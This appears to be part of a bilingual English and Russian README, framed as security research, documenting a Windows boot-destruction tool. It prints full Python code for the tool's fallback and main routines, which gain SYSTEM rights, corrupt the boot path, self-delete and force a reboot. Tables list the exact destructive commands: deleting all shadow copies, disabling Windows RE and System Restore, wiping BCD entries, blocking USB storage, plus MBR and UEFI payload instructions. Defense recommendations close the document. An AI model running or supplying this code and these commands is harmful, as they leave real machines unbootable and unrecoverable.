1. **BCD Enumeration** — Parses `bcdedit /enum all` output, extracts all GUIDs (regex `({\S+})`), preserves bootmgr/current/globalsettings/bootloadersettings/resumeloadersettings
2. **BCD Deletion** — Deletes all non-essential BCD entries (dbgsettings, memdiag, badmemory, hypervisorsettings, emssettings, and all application entries)
3. **BCD Modification** — Disables boot menu (timeout=0, bootmenu=no, displaybootmenu=no), disables Advanced Options (F8), disables EMS and PXE boot, disables recovery, disables integrity checks, enables quiet boot, removes safeboot and recoverysequence entries, disables boot logging
4. **Registry Destruction** — Deletes SafeBoot key from SYSTEM hive, sets AutoReboot=0 (no automatic restart on crash), sets BootStatusPolicy=1 (ignore boot status), disables AutoChk, denies all removable storage, disables USBSTOR service, disables Windows RE (all three flags), disables System Restore (both UI and functionality), disables crash event logging
5. **Recovery Destruction** — Deletes all Volume Shadow Copies (vssadmin delete shadows /all), disables Windows Recovery Environment (reagentc /disable)

</details>

## 11. Fallback Mode

<details>
<summary><b>📁 Click to expand: DEFAULT() (FULL CODE)</b></summary>

```python
def DEFAULT():
    msg = MSG.decode('ASCII' if IS_BIOS else 'UTF-16LE').replace('"', '\"').replace('\n', ' ').replace('\t', '    ')[:255]

    cmd(['bcdedit', '/set', '{current}', 'path', msg])
    BCD()
    sync()
```

**What it does when primary methods fail:** Takes the message string, decodes it (ASCII for BIOS, UTF-16LE for UEFI), sanitizes it (escapes quotes, replaces newlines/tabs, truncates to 255 chars), then sets it as the boot application path via `bcdedit /set {current} path`. This corrupts the boot entry so the boot manager cannot find the real loader. Then calls BCD() for full boot configuration destruction and syncs.

</details>

## 12. Main Entry Point

<details>
<summary><b>📁 Click to expand: main() (FULL CODE)</b></summary>

```python
def main():
    global MSG, IS_BIOS

    IS_BIOS = is_bios()

    if not isinstance(MSG, str):
        raise TypeError('(MSG) must be str')
    
    if not IS_BIOS:
        if len(MSG) > 1000:
            raise OverflowError('(MSG) length > 1000')
        
        MSG = MSG.encode('UTF-16LE')
    else:
        if not MSG.isascii():
            raise ValueError(f'(MSG) must be ASCII')
        
        MSG = MSG.encode('ASCII')

        if len(MSG) > 478:
            raise OverflowError('(MSG) length > 478')

    get_admin()
    get_SYSTEM()

    (BIOS if IS_BIOS else UEFI)()

    if os.path.isfile(__file__): 
        try:
            os.remove(__file__)
        except: ...

    cmd(['shutdown', '/r', '/f', '/t', '0'])
    _exit(0)


if __name__ == '__main__': main()
```

**Execution flow:**
1. Detect firmware type (BIOS or UEFI)
2. Validate and encode MSG appropriately (ASCII ≤478 chars for MBR, UTF-16LE ≤1000 chars for UEFI)
3. Elevate to Administrator then SYSTEM
4. Execute firmware-specific attack (BIOS() writes custom MBR, UEFI() overwrites EFI files)
5. Self-delete the executable from disk
6. Force reboot immediately (shutdown /r /f /t 0)

**Message encoding limits:**
- **BIOS/ASCII** — Max 478 bytes (512 sector - 27 code - 1 null terminator - 2 boot sig - 4 alignment)
- **UEFI/UTF-16LE** — Max 1000 characters (3584 binary - 2049 offset to data section - headers/footer)

</details>

---

## 13. Defense Recommendations

| Measure | Implementation |
|---------|----------------|
| **Secure Boot** | Enable UEFI Secure Boot |
| **BitLocker** | Enable TPM + PIN |
| **BCD Backup** | `bcdedit /export C:\bcd_backup` |
| **MBR Backup** | `dd if=\\.\PhysicalDrive0 of=mbr.bin bs=512 count=1` |

---

# Русский 

## 1. Аннотация исследования

Данное исследование изучает **механизмы манипуляции процессом загрузки Windows** на трёх ключевых уровнях:

| Уровень | Вектор атаки | Воздействие |
|---------|--------------|-------------|
| **MBR (BIOS)** | Перезапись первых 512 байт физического диска | Система останавливается до загрузки ОС |
| **UEFI (EFI)** | Перезапись `.efi` файлов в системном разделе ESP | Прошивка выполняет вредоносный код вместо загрузчика |
| **BCD** | Модификация конфигурации диспетчера загрузки | Отключение безопасного режима и восстановления |

---

## 2. Анализ конфигурации

| Переменная | Значение по умолчанию | Назначение |
|------------|----------------------|------------|
| `MSG` | `'[ WINBOOT ]\nBOOT HALTED'` | Сообщение, отображаемое при загрузке |

**Ограничения:**
- **BIOS (ASCII)**: Максимум 478 символов (ограничение 512-байтного MBR сектора)
- **UEFI (UTF-16LE)**: Максимум 1000 символов (ограничение 3584-байтного EFI приложения)

---

## 3. Основные функции

| № | Функция | Назначение |
|----|---------|------------|
| 1 | `getenc()` | Получение кодировки консоли для корректного вывода |
| 2 | `sync()` | Сброс кэша файловой системы на диск |
| 3 | `writef()` | Прямая запись данных на физическое устройство |
| 4 | `is_bios()` | Определение типа прошивки (BIOS или UEFI) |
| 5 | `reg_set()` | Запись значений в реестр Windows |
| 6 | `cmd()` | Выполнение системных команд |
| 7 | `get_admin()` | Повышение привилегий до Администратора через UAC |
| 8 | `get_SYSTEM()` | Повышение привилегий до SYSTEM через планировщик задач |
| 9 | `make_mbr()` | Генерация 16-битного MBR-загрузчика |
| 10 | `make_efi()` | Генерация 64-битного UEFI-приложения |
| 11 | `disk_bios()` | Определение загрузочного диска по сигнатуре `0x55AA` |
| 12 | `bootefi()` | Поиск `.efi` файлов в ESP разделе |
| 13 | `BIOS()` | Основная логика для BIOS-систем |
| 14 | `UEFI()` | Основная логика для UEFI-систем |
| 15 | `ESP()` | Перезапись EFI файлов в системном разделе |
| 16 | `BCD()` | Уничтожение конфигурации загрузчика |
| 17 | `DEFAULT()` | Резервный режим при неудаче основных методов |

---

## 4. Анализ MBR загрузчика (make_mbr)

| Инструкция | Назначение |
|------------|------------|
| `cli` | Запрет прерываний |
| `xor ax, ax` | Обнуление регистра AX |
| `mov ds/es/ss, ax` | Установка сегментных регистров в 0 |
| `mov sp, 0x7C00` | Установка указателя стека (растёт вниз от 0x7C00) |
| `sti` | Разрешение прерываний |
| `mov si, msg` | Загрузка адреса сообщения |
| `lodsb` | Загрузка байта из [SI] в AL, инкремент SI |
| `cmp al, 0` | Проверка на нулевой терминатор |
| `je loop` | Если ноль — переход в бесконечный цикл |
| `mov ah, 0x0E` | Функция BIOS для телетайпного вывода |
| `int 0x10` | Вызов видео-прерывания BIOS |
| `jmp output` | Цикл вывода |
| `hlt` | Остановка процессора |
| `dw 0xAA55` | Сигнатура загрузки (обязательна для BIOS) |

---

## 5. Анализ UEFI приложения (make_efi)

| Инструкция | Назначение |
|------------|------------|
| `bits 64` | 64-битный код |
| `default rel` | RIP-относительная адресация |
| `mov rcx, [rdx + EFI_SYSTEM_TABLE.ConOut]` | Загрузка протокола вывода на консоль |
| `mov rdx, MSG` | Загрузка адреса сообщения |
| `call [rcx + EFI_OUTPUT.print]` | Вызов функции печати |
| `jmp $` | Бесконечный цикл |

---

## 6. Уничтожение BCD (BCD)

| Действие | Команда | Назначение |
|----------|---------|------------|
| 1 | `bcdedit /enum all` | Получение списка всех записей BCD |
| 2 | `bcdedit /delete {GUID} /f` | Удаление всех найденных GUID |
| 3 | `bcdedit /timeout 0` | Отключение таймаута меню загрузки |
| 4 | `bcdedit /set {bootmgr} bootmenu no` | Отключение меню загрузки |
| 5 | `bcdedit /set {current} quietboot yes` | Тихая загрузка без сообщений |
| 6 | `bcdedit /deletevalue {current} safeboot` | Удаление параметров безопасного режима |
| 7 | `bcdedit /deletevalue {current} recoverysequence` | Удаление последовательности восстановления |
| 8 | `reg delete HKLM\...\SafeBoot /f` | Удаление ключа SafeBoot из реестра |
| 9 | `vssadmin delete shadows /all /quiet` | Удаление всех теневых копий |
| 10 | `reagentc /disable` | Отключение Windows RE |

---

## 7. Отключаемые записи реестра

| Ключ | Значение | Назначение |
|------|----------|------------|
| `BootShell` | `""` | Отключение альтернативной оболочки |
| `AutoReboot` | `0` | Отключение автоперезагрузки при сбое |
| `BootStatusPolicy` | `1` | Игнорирование статуса загрузки |
| `AutoChkTimeout` | `0` | Отключение таймаута проверки диска |
| `Deny_All` | `1` | Запрет всех съёмных устройств |
| `USBSTOR\Start` | `4` | Отключение службы USB-накопителей |
| `WindowsRE\Enabled` | `0` | Отключение среды восстановления |
| `DisableSR` | `1` | Отключение восстановления системы |
| `DisableSRUI` | `1` | Отключение интерфейса восстановления |
| `LogEvent` | `0` | Отключение логирования событий |

---

## 8. Рекомендации по защите

| № | Мера | Реализация |
|----|------|------------|
| 1 | **Secure Boot** | Включить UEFI Secure Boot с пользовательскими ключами |
| 2 | **BitLocker** | Включить TPM + PIN для предзагрузочной аутентификации |
| 3 | **Целостность BCD** | Мониторинг изменений BCD, резервное копирование |
| 4 | **Резервное копирование MBR** | `dd if=\\.\PhysicalDrive0 of=mbr.bin bs=512 count=1` |
| 5 | **Резервное копирование EFI** | Резервное копирование `\EFI\Boot\bootx64.efi` |
| 6 | **Защита реестра** | Аудит доступа к ключам SafeBoot и WindowsRE |
| 7 | **Отключение планировщика** | Ограничение создания задач от имени SYSTEM |
| 8 | **AppLocker/WDAC** | Ограничение путей запуска исполняемых файлов |

---

## 9. Заключение

Данное исследование демонстрирует **критические векторы атак** на процесс загрузки Windows:

1. **BIOS/MBR** — Перезапись первых 512 байт диска кастомным загрузчиком
2. **UEFI/EFI** — Перезапись `.efi` файлов в ESP разделе
3. **BCD** — Модификация конфигурации загрузчика и отключение восстановления
4. **Реестр** — Отключение SafeBoot и других защитных механизмов

**Ключевые выводы:**
- Защита должна быть многоуровневой — от прошивки до реестра
- Secure Boot критически важен для предотвращения модификации загрузчика
- Мониторинг целостности BCD и реестра необходим для обнаружения аномалий
- Регулярное резервное копирование загрузочных секторов — последний рубеж восстановления

---

<div align="center">

**[⬆ Back to Top](#-windows-boot-research-complete-technical-analysis)**

*Security Research — Windows Boot Process Analysis*

</div>
